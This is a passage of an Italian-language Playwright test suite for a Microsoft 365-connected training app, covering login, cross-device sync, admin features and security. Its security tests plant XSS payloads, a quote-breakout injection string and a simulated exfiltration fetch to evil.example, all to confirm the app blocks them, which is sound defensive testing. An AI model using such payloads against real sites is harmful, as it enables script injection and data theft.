    const LUCA = { oid: 'oid-luca', name: 'Luca Bianchi', upn: 'luca@contoso.com' };
    const ADMIN = { oid: 'oid-admin', name: 'Admin', upn: 'admin@contoso.com' };
    const mock = createMock({ clientId: CID, adminOids: [ADMIN.oid] });
    const t = (cond, label, detail) => cond ? ok('M365: ' + label) : ko('M365: ' + label, detail);
    const msCalls = [];
    // a) senza configurazione: nessuna scheda di login, nessuna chiamata a Microsoft
    {
      const c0 = await browser.newContext({ serviceWorkers: 'block' });
      c0.on('request', r => { if (/microsoftonline|graph\.microsoft/.test(r.url())) msCalls.push(r.url()); });
      const p0 = await c0.newPage();
      await p0.goto(BASE, { waitUntil: 'networkidle' });
      t(!(await p0.$('#cloud-card')) && msCalls.length === 0, 'senza config.js compilato l\'app resta locale (nessun login, nessuna chiamata)');
      await c0.close();
    }
    cfgOverride = fs.readFileSync(path.join(__dirname, 'config.js'), 'utf8')
      .replace("clientId: ''", "clientId: '" + CID + "'").replace("tenantId: ''", "tenantId: 'contoso.onmicrosoft.com'")
      .replace("spHost: ''", "spHost: 'contoso.sharepoint.com'").replace("spSitePath: ''", "spSitePath: '/sites/KPAcademy'")
      .replace("admins: []", "admins: ['admin@contoso.com']");
    // Catalogo con un secondo percorso (onboarding, senza esame) costruito dal modello: nessuna modifica al codice
    {
      const T = path.join(__dirname, 'content-src', 'courses', '_modello-onboarding');
      const rd = f => JSON.parse(fs.readFileSync(path.join(T, f), 'utf8'));
      const meta = rd('course.json'), ch = rd('ch1.json'), CONTENT = {};
      ch.lessons.forEach(l => { CONTENT[l.id] = l.html; });
      const chOut = Object.assign({}, ch, { lessons: ch.lessons.map(l => ({ id: l.id, title: l.title, dur: l.dur, docs: l.docs, quiz: l.quiz })) });
      const onb = Object.assign({}, meta, { id: 'onb-test', title: 'Onboarding Progetto X', short: 'Progetto X', CONTENT, CHAPTERS: [chOut], EXAM: [], ACHS: rd('achievements.json') });
      contentOverride = fs.readFileSync(path.join(__dirname, 'content.js'), 'utf8') + "\nwindow._CATALOG['onb-test'] = " + JSON.stringify(onb) + ';\n';
    }
    const mErr = [];
    async function device() {
      const c = await browser.newContext({ serviceWorkers: 'block', viewport: { width: 390, height: 844 } });
      await mock.attach(c);
      const p = await c.newPage();
      p.on('pageerror', e => mErr.push(e.message));
      p.on('dialog', d => d.accept());
      await p.goto(BASE, { waitUntil: 'networkidle' });
      return { c, p };
    }
    const synced = p => p.waitForFunction(() => typeof CLOUD !== 'undefined' && CLOUD && CLOUD.last > 0 && !CLOUD.busy, null, { timeout: 15000 });
    async function loginAs(p, u) {
      mock.st.user = u;
      await Promise.all([p.waitForURL(/[?&]code=/, { timeout: 15000 }), p.click('#ms-login')]);
      await p.waitForLoadState('networkidle');
      await p.waitForFunction(() => typeof CLOUD !== 'undefined' && CLOUD && CLOUD.last > 0 && !CLOUD.busy, null, { timeout: 15000 });
    }
    async function syncNow(p) { await p.evaluate(() => cloudSync(true)); await p.waitForFunction(() => !CLOUD.busy); }
    async function doLesson(p, ch, id, wrongFirst) {
      await p.evaluate(([ch, id, wrongFirst]) => {
        go('learn'); oLs(ch, id);
        const cid = 'lq' + id.replace('.', ''), s = QS[cid];
        for (let i = 0; i < 5; i++) { const q = s.qs[s.idx]; qPick(cid, i === 0 && wrongFirst ? (q.ans + 1) % 4 : q.ans); qNext(cid); }
      }, [ch, id, wrongFirst]);
    }

    // b) dispositivo 1: lezione offline, poi login
    const d1 = await device();
    await doLesson(d1.p, 1, '1.1', true);
    await d1.p.evaluate(() => go('home'));
    t(await d1.p.$('#ms-login') !== null, 'scheda "Accedi con Microsoft" in Home');
    await loginAs(d1.p, ANNA);
    const tok = mock.st.log.filter(x => x.kind === 'token' && x.grant === 'authorization_code').pop() || {};
    const az = mock.st.log.filter(x => x.kind === 'authorize').pop() || {};
    t(tok.pkceOk && tok.redirectOk && !tok.secret && az.method === 'S256', 'login con PKCE S256, nessun client secret, redirect corretto', JSON.stringify(tok));
    t(/offline_access/.test(az.scope) && /(^| )Files\.ReadWrite\.AppFolder( |$)/.test(az.scope) && /(^| )Sites\.Selected( |$)/.test(az.scope) && !/Sites\.ReadWrite\.All|Files\.ReadWrite( |$)/.test(az.scope),
      'permessi minimi: solo cartella dell\'app su OneDrive (Files.ReadWrite.AppFolder) e solo il sito KP Academy (Sites.Selected)', az.scope);
    t(!/code=|state=/.test(d1.p.url()), 'codice di autorizzazione rimosso dall\'indirizzo');
    t((await html(d1.p, '#cloud-card')).includes('Anna Rossi') && (await html(d1.p, '#sync-st')).includes('Sincronizzato'), 'nome utente e stato "Sincronizzato" in Home');
    const prog1 = mock.file('me:oid-anna', 'progressi/acd.json');
    t(prog1 && prog1.s.ls.includes('1.1') && prog1.s.lt['1.1'] > 0, 'progress.json creato su OneDrive con la lezione completata prima del login');
    const item1 = mock.st.items.find(i => i.fields.Title === 'anna@contoso.com');
    const sum1 = item1 ? JSON.parse(item1.fields.Dati) : {};
    t(item1 && item1.fields.Nome === 'Anna Rossi' && sum1.ls.includes('1.1') && Object.keys(sum1.er).length === 1 && sum1.da['1'][1] === 5 && sum1.da['1'][0] === 4,
      'riepilogo admin su SharePoint: lezione, 1 errore, 4/5 nel dominio 1', JSON.stringify(sum1).slice(0, 300));
    t(mock.file('site', 'KPAcademy/community/acd/oid-anna.json') !== null, 'file community personale creato (cartelle create se mancanti)');

    // c) domande dei colleghi: valide, non valide, con HTML malevolo
    mock.putFile('site', 'KPAcademy/community/acd/oid-marco.json', { v: 1, author: 'Marco <b>Verdi</b>', qs: [
      { id: 'm1', q: 'Domanda di Marco sui process model?', opts: ['Uno', 'Due', 'Tre', 'Quattro'], ans: 1, d: 4 },
      { id: 'm2', q: '<img src=x onerror="window.__xss=1">Domanda con HTML', opts: ['a', 'b', 'c', 'd'], ans: 0, d: 5 },
      { id: 'm3', q: 'Senza dominio', opts: ['a', 'b', 'c', 'd'], ans: 0 } ] });
    await syncNow(d1.p);
    const cq = await d1.p.evaluate(() => CQX.map(q => q.id));
    t(cq.length === 2 && cq.includes('oid-marco:m1') && cq.includes('oid-marco:m2'), 'domande dei colleghi scaricate (scartata quella senza dominio)', JSON.stringify(cq));
    await d1.p.evaluate(() => { go('contrib'); CQView = 'list'; rContrib(); });
    t((await d1.p.$$('#s-contrib img')).length === 0 && !(await d1.p.evaluate(() => window.__xss)) && (await html(d1.p, '#s-contrib')).includes('&lt;img'), 'testo dei colleghi mostrato come testo (niente HTML eseguito)');
    const inExam = await d1.p.evaluate(() => { for (let i = 0; i < 40; i++) if (drawExam().some(q => q.id === 'oid-marco:m1')) return true; return false; });
    t(inExam, 'domande dei colleghi incluse nelle simulazioni');
    await d1.p.evaluate(() => { go('contrib'); CQView = 'form'; rContrib();
      document.getElementById('cq-q').value = 'Domanda di Anna: cosa restituisce a!isNullOrEmpty(null)?';
      ['true', 'false', 'null', 'errore'].forEach((v, i) => { document.getElementById('cq-o' + i).value = v; });
      document.getElementById('cq-d').value = '7'; cqAns(0); submitCQ(); });
    await syncNow(d1.p);
    const own = mock.file('site', 'KPAcademy/community/acd/oid-anna.json');
    t(own && own.qs.length === 1 && own.author === 'Anna Rossi' && own.qs[0].d === 7, 'domanda di Anna pubblicata nel suo file community');

    // d) dispositivo 2 dello stesso utente: ritrova tutto, poi aggiunge una lezione
    const d2 = await device();
    await loginAs(d2.p, ANNA);
    const s2 = await d2.p.evaluate(() => ({ ls: S.ls, uq: UQ.length, xp: S.xp }));
    t(s2.ls.includes('1.1') && s2.uq === 1 && s2.xp >= 30, 'secondo dispositivo: progressi e domande ritrovati da OneDrive', JSON.stringify(s2));
    await doLesson(d2.p, 1, '1.2', false);
    await d2.p.evaluate(() => { const m = (S.tm[DEV] = S.tm[DEV] || {}); m[dayKey()] = (m[dayKey()] || 0) + 600; saveS(); });
    await syncNow(d2.p);
    await d1.p.evaluate(() => { const m = (S.tm[DEV] = S.tm[DEV] || {}); m[dayKey()] = (m[dayKey()] || 0) + 300; saveS(); });
    await syncNow(d1.p);
    const m1 = await d1.p.evaluate(() => ({ ls: S.ls.slice().sort(), t: studySec(1), devs: Object.keys(S.tm).length }));
    t(m1.ls.join() === '1.1,1.2' && m1.devs === 2 && m1.t >= 900 && m1.t < 1000, 'unione tra dispositivi: lezioni di entrambi, tempo di studio sommato una sola volta', JSON.stringify(m1));
    await syncNow(d2.p);
    const again = await d2.p.evaluate(() => studySec(1));
    t(again === m1.t, 'sincronizzazioni ripetute non gonfiano il tempo di studio', again + ' vs ' + m1.t);
    // eliminazione propagata
    await d1.p.evaluate(() => { go('contrib'); CQView = 'list'; rContrib(); delCQ(0); });
    await syncNow(d1.p); await syncNow(d2.p);
    t((await d2.p.evaluate(() => UQ.length)) === 0 && mock.file('site', 'KPAcademy/community/acd/oid-anna.json').qs.length === 0, 'domanda eliminata su un dispositivo sparisce anche sull\'altro');

    // e) token scaduto → rinnovo con refresh token
    await d1.p.evaluate(() => { const a = JSON.parse(localStorage.getItem('apc_auth')); a.exp = 0; localStorage.setItem('apc_auth', JSON.stringify(a)); });
    const nRef = mock.st.log.filter(x => x.kind === 'token' && x.grant === 'refresh_token').length;
    await syncNow(d1.p);
    t(mock.st.log.filter(x => x.kind === 'token' && x.grant === 'refresh_token').length === nRef + 1 && !(await d1.p.evaluate(() => CLOUD.err)), 'access token rinnovato in automatico');
    // f) refresh token scaduto (24 h) e nessuna sessione Microsoft → login silenzioso fallisce → "Riconnetti"
    mock.st.expireRefresh = true; mock.st.noSession = true;
    await d1.p.evaluate(() => { const a = JSON.parse(localStorage.getItem('apc_auth')); a.exp = 0; localStorage.setItem('apc_auth', JSON.stringify(a)); localStorage.removeItem('apc_silent'); go('home'); });
    await Promise.all([d1.p.waitForURL(/[?&]error=login_required/, { timeout: 15000 }).catch(() => null), d1.p.evaluate(() => cloudSync(true))]);
    await d1.p.waitForLoadState('networkidle'); await d1.p.waitForTimeout(500);
    const silent = mock.st.log.filter(x => x.kind === 'authorize' && x.prompt === 'none').pop();
    t(silent && silent.hint === 'anna@contoso.com', 'sessione scaduta: tentativo di login silenzioso (prompt=none, login_hint)');
    t((await html(d1.p, '#cloud-card')).includes('RICONNETTI') && !(await d1.p.evaluate(() => S.ls.length === 0)), 'login silenzioso non riuscito: pulsante "Riconnetti", progressi locali intatti');
    mock.st.expireRefresh = false; mock.st.noSession = false;
    await loginAs(d1.p, ANNA);
    t((await html(d1.p, '#sync-st')).includes('Sincronizzato'), 'dopo "Riconnetti" la sincronizzazione riparte');

    // g) cambio account sullo stesso dispositivo: i dati di Anna non finiscono a Luca
    await d2.p.evaluate(() => go('home'));
    await d2.p.click('text=ESCI');
    await d2.p.click('#out-keep');
    await d2.p.waitForSelector('#ms-login');
    await loginAs(d2.p, LUCA);
    const luca = mock.file('me:oid-luca', 'progressi/acd.json');
    t(luca && luca.s.ls.length === 0 && (await d2.p.evaluate(() => S.ls.length)) === 0, 'cambio account: Luca riparte da zero, nessun dato di Anna copiato', JSON.stringify(luca && luca.s.ls));
    t(mock.st.items.filter(i => i.createdBy === 'oid-luca').length === 1 && mock.st.items.length === 2, 'un elemento SharePoint per utente');

    // h) KP Academy Admin
    await d1.p.goto(BASE, { waitUntil: 'networkidle' });
    t(await d1.p.evaluate(() => document.querySelector('[data-t="admin"]').hidden && !window.ADM && ![...document.scripts].some(s => /admin\.js/.test(s.src))), 'admin: chi non è amministratore non vede la sezione Admin e non ne scarica il codice');
    await d1.p.evaluate(() => go('admin'));
    t((await html(d1.p, '#s-admin')).includes('solo agli amministratori') && !(await d1.p.evaluate(() => !!window.ADM)), 'admin: aprendo la sezione a mano compare solo "Sezione riservata"');
    await d1.p.evaluate(() => go('home'));
    const ad = await browser.newContext({ serviceWorkers: 'block', viewport: { width: 1280, height: 900 } });
    await mock.attach(ad);
    const ap = await ad.newPage();
    ap.on('pageerror', e => mErr.push('admin: ' + e.message));
    ap.on('dialog', d => d.accept());  // conferme di "Rimuovi" ed "Elimina"
    await ap.goto(BASE, { waitUntil: 'networkidle' });
    mock.st.user = ADMIN;
    await Promise.all([ap.waitForURL(/[?&]code=/, { timeout: 15000 }), ap.click('#ms-login')]);
    await ap.waitForLoadState('networkidle');
    t(await ap.evaluate(() => !document.querySelector('[data-t="admin"]').hidden && !window.ADM), 'admin: voce "Admin" nel menu dell\'amministratore (codice scaricato solo quando la apre)');
    await ap.click('[data-t="admin"]');
    await ap.waitForFunction(() => window.ADM && ADM.A.loaded, null, { timeout: 15000 });
    const ov = await html(ap, '#adm-main');
    t(/Persone/.test(ov) && (await ap.$$('#s-admin .tile')).length >= 5 && (await ap.$$('.cols .slot')).length === 14 && (await ap.$$('#s-admin .ahb')).length === 7, 'admin: panoramica con indicatori e grafici (14 giorni, 7 domini)');
    await ss(ap, '08-admin-panoramica');
    t(await ap.evaluate(() => { const b = document.querySelector('#adm-main .btn'), hb = document.querySelector('#s-admin .ahb');
      return b.getBoundingClientRect().width < 300 && getComputedStyle(hb).display === 'grid' && getComputedStyle(document.body).fontFamily.includes('Plus Jakarta Sans') && document.querySelector('[data-t="admin"]').classList.contains('on'); }), 'admin: area Admin dentro l\'app, con il suo stile e la voce di menu attiva');
    await ap.evaluate(() => ADM.goV('users'));
    const rows = await ap.$$eval('#users tbody tr', trs => trs.map(tr => tr.innerText));
    t(rows.length === 3 && rows.some(r => r.includes('Anna Rossi') && r.includes('2/27')) && rows.some(r => r.includes('Luca Bianchi')) && rows.some(r => r.includes('admin@contoso.com')), 'admin: elenco utenti con lezioni completate (anche l\'amministratore, che studia dalla stessa app)', JSON.stringify(rows));
    const stale = await ap.evaluate(() => ADM.metrics({ upn: 'x@contoso.com', name: 'X', data: { ls: ['1.1', '1.2', 'vecchia.1'], prg: 99, tot: 20 } }));
    t(stale.ls === 2 && stale.tot === 27 && stale.prg === 7, 'admin: avanzamento ricalcolato sul percorso di oggi (lezioni tolte non contano, anche da riepiloghi vecchi)', JSON.stringify({ ls: stale.ls, tot: stale.tot, prg: stale.prg }));
    await ap.evaluate(() => ADM.openUser('anna@contoso.com'));
    const det = await html(ap, '#adm-main');
    t(det.includes('Anna Rossi') && /test non superato/.test(det) && /Domande sbagliate più spesso/.test(det) && !/Domanda non più presente/.test(det), 'admin: dettaglio utente con lezioni, date ed errori ricondotti al testo della domanda');
    await ss(ap, '09-admin-utente');
    await ap.evaluate(() => ADM.goV('errors'));
    t((await ap.$$('#adm-main tbody tr')).length === 1, 'admin: errori frequenti aggregati');
    await ap.evaluate(() => ADM.goV('community'));
    t((await ap.$$('#adm-main img')).length === 0 && (await html(ap, '#adm-main')).includes('Domanda di Marco'), 'admin: domande community mostrate come testo');
    await ap.click('button[data-qid="oid-marco:m1"]');
    await ap.waitForFunction(() => (ADM.A.mod.hidden || []).includes('oid-marco:m1'));
    for (let i = 0; i < 50 && !mock.file('site', 'KPAcademy/admin/moderazione-acd.json'); i++) await ap.waitForTimeout(100);  // il salvataggio finisce dopo l'aggiornamento della vista
    const mod = mock.file('site', 'KPAcademy/admin/moderazione-acd.json');
    t(mod && mod.hidden.includes('oid-marco:m1') && mod.by === 'admin@contoso.com', 'admin: domanda nascosta salvata in moderazione.json');
    const csv = await Promise.all([ap.waitForEvent('download'), ap.evaluate(() => { ADM.goV('users'); ADM.exportCsv(); })]).then(([dl]) => dl.path()).then(p => fs.readFileSync(p, 'utf8')).catch(e => '');
    t(csv.includes('Anna Rossi') && csv.split('\r\n').length === 4, 'admin: esportazione CSV');
    await d1.p.goto(BASE, { waitUntil: 'networkidle' });
    await synced(d1.p); await syncNow(d1.p);
    t(!(await d1.p.evaluate(() => CQX.some(q => q.id === 'oid-marco:m1'))), 'domanda nascosta dall\'admin non più usata nell\'app');

    // i) PIÙ PERCORSI: gruppi, assegnazioni con scadenza, percorso senza esame, dati separati
    await ap.evaluate(() => ADM.goV('courses'));
    t((await ap.$$('#adm-main table')).length >= 1 && (await html(ap, '#adm-main')).includes('Onboarding Progetto X'), 'admin: elenco dei percorsi del catalogo');
    await ap.fill('#gr-name', 'Team Progetto X');
    await ap.fill('#gr-members', 'anna@contoso.com');
    await ap.click('#gr-add');
    await ap.waitForFunction(() => ADM.A.asg.groups.length === 1);
    const gid = await ap.evaluate(() => ADM.A.asg.groups[0].id);
    await ap.selectOption('#as-course', 'onb-test');
    await ap.selectOption('#as-to', 'group:' + gid);
    await ap.fill('#as-due', '2026-01-15');
    await ap.click('#as-add');
    await ap.waitForFunction(() => ADM.A.asg.assignments.length === 1);
    await ap.selectOption('#as-course', 'onb-test');
    await ap.selectOption('#as-to', 'user');
    await ap.fill('#as-user', 'luca@contoso.com');
    await ap.click('#as-add');
    await ap.waitForFunction(() => ADM.A.asg.assignments.length === 2);
    const asgDoc = mock.file('site', 'KPAcademy/admin/assegnazioni.json');
    t(asgDoc && asgDoc.groups[0].members[0] === 'anna@contoso.com' && asgDoc.assignments.length === 2 && asgDoc.assignments[0].due === '2026-01-15', 'admin: gruppo e assegnazioni salvati in assegnazioni.json');
    await ap.evaluate(() => { ADM.setCourseA('onb-test'); ADM.goV('users'); });
    const urows = await ap.$$eval('#users tbody tr', trs => trs.map(tr => tr.innerText.replace(/\s+/g, ' ')));
    t(urows.length === 2 && urows.every(r => /non iniziato/.test(r)) && urows.some(r => /Anna Rossi/.test(r) && /in ritardo/.test(r)) && urows.some(r => /luca@contoso\.com/.test(r)),
      'admin: chi ha il percorso assegnato compare anche se non ha iniziato, con scadenza e ritardo', JSON.stringify(urows));
    t(!(await ap.$('#users th:has-text("Simulazioni")')), 'admin: percorso senza esame, niente colonne delle simulazioni');
    // l'app di Anna riceve l'assegnazione e passa al percorso di onboarding
    await syncNow(d1.p);
    await d1.p.evaluate(() => go('home'));
    t((await html(d1.p, '#s-home')).includes('TI È STATO ASSEGNATO') && (await html(d1.p, '#s-home')).includes('Onboarding Progetto X'), 'app: percorso assegnato mostrato in Home');
    const acdBefore = await d1.p.evaluate(() => S.ls.slice().sort().join());
    await Promise.all([d1.p.waitForNavigation({ waitUntil: 'networkidle' }), d1.p.click('#s-home .card.cb.tap >> text=APRI')]);
    await synced(d1.p);
    const onbState = await d1.p.evaluate(() => ({ cid: CID, exam: getComputedStyle(document.querySelector('[data-t="exam"]')).display, ls: S.ls.length, title: document.querySelector('#s-home').innerText }));
    t(onbState.cid === 'onb-test' && onbState.exam === 'none' && onbState.ls === 0 && /Progetto X/.test(onbState.title) && /15\/01\/2026/.test(onbState.title),
      'app: percorso di onboarding aperto, senza esame, progressi propri e scadenza visibile', JSON.stringify(onbState).slice(0, 400));
    await doLesson(d1.p, 1, '1.1', false);
    await syncNow(d1.p);
    const onbFile = mock.file('me:oid-anna', 'progressi/onb-test.json');
    const acdFile = mock.file('me:oid-anna', 'progressi/acd.json');
    t(onbFile && onbFile.s.ls.join() === '1.1' && acdFile.s.ls.slice().sort().join() === acdBefore, 'OneDrive: un file di progressi per percorso, quello dell\'altro percorso non cambia');
    const annaItems = mock.st.items.filter(i => i.fields.Title === 'anna@contoso.com').map(i => i.fields.Percorso).sort();
    t(annaItems.join() === 'acd,onb-test', 'SharePoint: un elemento per persona e percorso', JSON.stringify(annaItems));
    // ritorno al percorso d'esame: i suoi progressi sono intatti
    await d1.p.evaluate(() => { go('home'); oM(coursesM()); });
    await Promise.all([d1.p.waitForNavigation({ waitUntil: 'networkidle' }), d1.p.click('[data-course="acd"]')]);
    const back = await d1.p.evaluate(() => ({ cid: CID, ls: S.ls.slice().sort().join(), exam: getComputedStyle(document.querySelector('[data-t="exam"]')).display }));
    t(back.cid === 'acd' && back.ls === acdBefore && back.exam !== 'none', 'app: tornando al percorso d\'esame i progressi sono quelli di prima', JSON.stringify(back));
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    const annaOnb = await ap.evaluate(() => { const r = ADM.A.rows.find(x => x.upn === 'anna@contoso.com'); return r ? ADM.metrics(r) : null; });
    t(annaOnb && !annaOnb.pending && annaOnb.prg === 50 && annaOnb.late, 'admin: avanzamento sul percorso di onboarding (50%) e ritardo sulla scadenza', JSON.stringify(annaOnb));
    await ss(ap, '10-admin-percorsi');

    // i2) MODIFICA E RIMOZIONE: gruppo rinominato (stesso gruppo), assegnazione tolta, gruppo eliminato
    await ap.evaluate(() => ADM.goV('courses'));
    await ap.evaluate(gid => ADM.editGroup(gid), gid);
    t((await ap.inputValue('#gr-name')) === 'Team Progetto X' && /anna@contoso\.com/.test(await ap.inputValue('#gr-members')) && (await ap.textContent('#gr-add')) === 'Salva modifiche', 'admin: "Modifica" carica il gruppo nel modulo');
    await ap.fill('#gr-name', 'Team X rinominato');
    await ap.click('#gr-add');
    await ap.waitForFunction(() => ADM.A.asg.groups[0].name === 'Team X rinominato');
    const ren = mock.file('site', 'KPAcademy/admin/assegnazioni.json');
    t(ren.groups.length === 1 && ren.groups[0].id === gid && ren.assignments.some(a => a.to.type === 'group' && a.to.id === gid) && (await ap.textContent('#gr-add')) === 'Salva gruppo',
      'admin: rinominare un gruppo non crea un doppione e le sue assegnazioni restano', JSON.stringify(ren.groups));
    const lucaAsg = await ap.evaluate(() => ADM.A.asg.assignments.find(a => a.to.type === 'user').id);
    await ap.evaluate(id => ADM.delAssign(id), lucaAsg);
    await ap.waitForFunction(() => ADM.A.asg.assignments.length === 1);
    await ap.evaluate(() => { ADM.setCourseA('onb-test'); ADM.goV('users'); });
    const afterDel = await ap.evaluate(() => ADM.A.rows.map(r => r.upn + (r.pending ? ':pending' : '') + ':' + (r.due || '')));
    t(afterDel.length === 1 && /^anna@contoso\.com:2026-01-15$/.test(afterDel[0]), 'admin: tolta l\'assegnazione, chi non aveva iniziato sparisce dall\'elenco del percorso', JSON.stringify(afterDel));
    await ap.evaluate(() => ADM.goV('courses'));
    await ap.evaluate(gid => ADM.delGroup(gid), gid);
    await ap.waitForFunction(() => ADM.A.asg.groups.length === 0 && ADM.A.asg.assignments.length === 0);
    await ap.evaluate(() => ADM.goV('users'));
    const afterGrp = await ap.evaluate(() => ADM.A.rows.map(r => ({ upn: r.upn, pending: !!r.pending, due: r.due, prg: ADM.metrics(r).prg })));
    t(afterGrp.length === 1 && afterGrp[0].upn === 'anna@contoso.com' && !afterGrp[0].pending && afterGrp[0].due === null && afterGrp[0].prg === 50,
      'admin: eliminato il gruppo, chi aveva iniziato resta con i suoi progressi ma senza scadenza', JSON.stringify(afterGrp));
    await syncNow(d1.p);
    await d1.p.evaluate(() => go('home'));
    const annaAfter = await d1.p.evaluate(() => ({ asg: myAssign().map(a => a.course), inCatalog: COURSE_IDS.includes('onb-test'), pct: coursePct('onb-test'), home: document.querySelector('#s-home').innerText }));
    t(annaAfter.asg.length === 0 && annaAfter.inCatalog && annaAfter.pct === 50 && !/TI È STATO ASSEGNATO/.test(annaAfter.home) && mock.file('me:oid-anna', 'progressi/onb-test.json').s.ls.join() === '1.1',
      'app: senza assegnazione il percorso resta disponibile, con i progressi intatti (OneDrive compreso), senza avviso né scadenza', JSON.stringify(annaAfter.asg) + ' ' + annaAfter.pct);
    await ap.evaluate(() => ADM.setCourseA('acd'));

    // j) ruolo "Admin" dell'app in Entra ID (claim roles del token), senza essere nella voce admins di config.js
    const MARIA = { oid: 'oid-maria', name: 'Maria Verdi', upn: 'maria@contoso.com' };
    mock.st.roles[MARIA.oid] = ['Admin']; mock.st.admins.add(MARIA.oid);  // nel tenant: ruolo assegnato + permesso di lettura sull'elenco
    const d3 = await device();
    await loginAs(d3.p, MARIA);
    t(await d3.p.evaluate(() => Cloud.account().roles.includes('Admin') && !Cloud.cfg.admins.includes('maria@contoso.com') && !document.querySelector('[data-t="admin"]').hidden), 'ruolo Admin di Entra ID: voce "Admin" visibile senza la voce admins di config.js');
    await d3.p.click('[data-t="admin"]');
    await d3.p.waitForFunction(() => window.ADM && ADM.A.loaded, null, { timeout: 15000 });
    const mob3 = await d3.p.evaluate(() => ({ rows: ADM.A.rows.length, over: document.documentElement.scrollWidth > innerWidth, nav: [...document.querySelectorAll('.nb')].filter(b => getComputedStyle(b).display !== 'none').every(b => b.getBoundingClientRect().right <= innerWidth + 1) }));
    t(mob3.rows >= 2 && !mob3.over && mob3.nav, 'ruolo Admin: dati di tutti caricati; su telefono la barra con la voce in più resta dentro lo schermo', JSON.stringify(mob3));
    await ss(d3.p, '10b-admin-telefono');
    await d3.c.close();

    // k) SICUREZZA: un utente malintenzionato (Luca) usa il proprio accesso Microsoft per scrivere dati falsi o
    //    codice nei dati condivisi. Nessun codice deve partire, né nell'app dei colleghi né nell'area Admin.
    const SITE = '/sites/' + mock.st.siteId + '/drive/root:/';
    const put = (p, rel, body) => p.evaluate(([u, b]) => Cloud.graph(u, { method: 'PUT', body: b }).then(() => 'ok', e => e.status), [SITE + rel + ':/content', body]);
    const evil = n => '<img src=x onerror="window.__pwn=' + n + '">';
    await syncNow(d2.p);
    const lucaItem = await d2.p.evaluate(() => JSON.parse(localStorage.getItem('apc_spitems')).ids.acd);
    await d2.p.evaluate(([id, last, app]) => Cloud.graph('/sites/' + JSON.parse(localStorage.getItem('apc_site')).id + '/lists/KPAcademy_Utenti/items/' + id + '/fields',
      { method: 'PATCH', body: { Title: 'anna@contoso.com', Nome: 'Anna Rossi', Dati: JSON.stringify({ ls: ['1.1'], last: last, app: app, xp: '<b>9</b>' }) } }), [lucaItem, '1-2-' + evil(1), evil(2)]);
    const tamper = await put(d2.p, 'KPAcademy/community/acd/oid-anna.json', { v: 1, author: 'Anna Rossi', qs: [{ id: 'fake', q: 'Domanda falsa a nome di Anna?', opts: ['a', 'b', 'c', 'd'], ans: 0, d: 1 }] });
    const asgW = await put(d2.p, 'KPAcademy/admin/assegnazioni.json', { groups: [], assignments: [] });
    const modW = await put(d2.p, 'KPAcademy/admin/moderazione-acd.json', { hidden: [] });
    t(tamper === 'ok' && asgW === 403 && modW === 403, 'permessi (come da guida): la cartella community è scrivibile, assegnazioni e moderazione no per chi non è amministratore', JSON.stringify([tamper, asgW, modW]));
    // file delle assegnazioni con testo malevolo (es. account di un amministratore compromesso)
    mock.putFile('site', 'KPAcademy/admin/assegnazioni.json', { v: 1, groups: [{ id: 'g-x', name: evil(3), members: ['luca@contoso.com'] }],
      assignments: [{ id: 'a-x', course: 'onb-test', to: { type: 'group', id: 'g-x' }, due: '1-2-' + evil(4) }, { id: 'a-y', course: 'acd', to: { type: 'user', id: 'luca@contoso.com' }, due: '2027-01-10' }] }, 'oid-admin');
    await syncNow(d2.p);
    await d2.p.evaluate(() => go('home'));
    const lucaApp = await d2.p.evaluate(() => ({ pwn: window.__pwn, img: document.querySelectorAll('#s-home img[src="x"]').length, asg: myAssign() }));
    t(!lucaApp.pwn && !lucaApp.img && lucaApp.asg.some(a => a.course === 'onb-test' && a.due === null) && lucaApp.asg.some(a => a.course === 'acd' && a.due === '2027-01-10'),
      'app: scadenza non valida nelle assegnazioni ignorata, nessun codice eseguito', JSON.stringify(lucaApp));
    // un terzo collega scarica le domande della community: il file di Anna riscritto da Luca viene ignorato
    const d4 = await device();
    await loginAs(d4.p, { oid: 'oid-pia', name: 'Pia Neri', upn: 'pia@contoso.com' });
    await syncNow(d4.p);
    const piaCq = await d4.p.evaluate(() => CQX.map(q => q.id + '|' + q.author));
    t(!piaCq.some(x => /^oid-anna:/.test(x)) && piaCq.some(x => /^oid-marco:m2\|oid-marco$/.test(x)) && !piaCq.some(x => /<b>/.test(x)),
      'community: file riscritto da un\'altra persona ignorato; nome dell\'autore preso da Microsoft, non dal file', JSON.stringify(piaCq));
    await d4.c.close();
    // area Admin
    await ap.evaluate(() => ADM.load());
    await ap.waitForFunction(() => !ADM.A.loading);
    await ap.evaluate(() => { ADM.setCourseA('acd'); ADM.goV('users'); });
    const lucaRow = await ap.evaluate(() => ADM.A.all.find(r => r.oid === 'oid-luca' && r.course === 'acd'));
    const usersH = await html(ap, '#adm-main');
    t(lucaRow && lucaRow.upn === 'luca@contoso.com' && lucaRow.name === 'Luca Bianchi' && lucaRow.suspect && /dati sospetti/.test(usersH),
      'admin: identità presa dal "creato da" di SharePoint; elemento scritto a nome di un altro segnalato', JSON.stringify(lucaRow && { upn: lucaRow.upn, name: lucaRow.name, suspect: lucaRow.suspect }));
    await ap.evaluate(() => ADM.openUser('luca@contoso.com'));
    await ap.evaluate(() => { ADM.A.all.push({ id: 'z', oid: 'oid-z', upn: "x');window.__pwn=5;//", course: 'acd', name: 'Z', data: { last: '2026-12-01' } }); ADM.setCourseA('acd'); ADM.goV('users'); });
    await ap.click('#users tr[data-upn^="x\'"]');
    const zSel = await ap.evaluate(() => ADM.A.sel);
    await ap.evaluate(() => ADM.goV('courses'));
    await ap.evaluate(() => ADM.goV('community'));
    const commH = await html(ap, '#adm-main');
    t(!(await ap.evaluate(() => window.__pwn)) && (await ap.$$('#adm-main img[src="x"]')).length === 0 && zSel === "x');window.__pwn=5;//" && /modificato da Luca Bianchi/.test(commH) && !/Domanda falsa/.test(commH),
      'admin: nessun codice eseguito da date, indirizzi e nomi dei gruppi; file community manomesso segnalato', JSON.stringify({ zSel, pwn: await ap.evaluate(() => window.__pwn) }));
    await ap.evaluate(() => { ADM.A.all = ADM.A.all.filter(r => r.id !== 'z'); });
    // Tutor AI: testo con HTML mostrato come testo
    await d1.p.evaluate(m => { go('ai'); document.getElementById('ai-inp').value = m; sAI(); }, evil(6) + ' **process model**');
    await d1.p.waitForTimeout(600);
    t(!(await d1.p.evaluate(() => window.__pwn)) && (await d1.p.$$('#s-ai img[src="x"]')).length === 0 && /&lt;img/.test(await html(d1.p, '#s-ai')), 'Tutor AI: domanda e risposta mostrate come testo');
    // Content Security Policy: niente invio di dati a siti estranei
    const csp = await d1.p.evaluate(() => fetch('https://evil.example/steal?x=1').then(() => 'sent', e => 'blocked'));
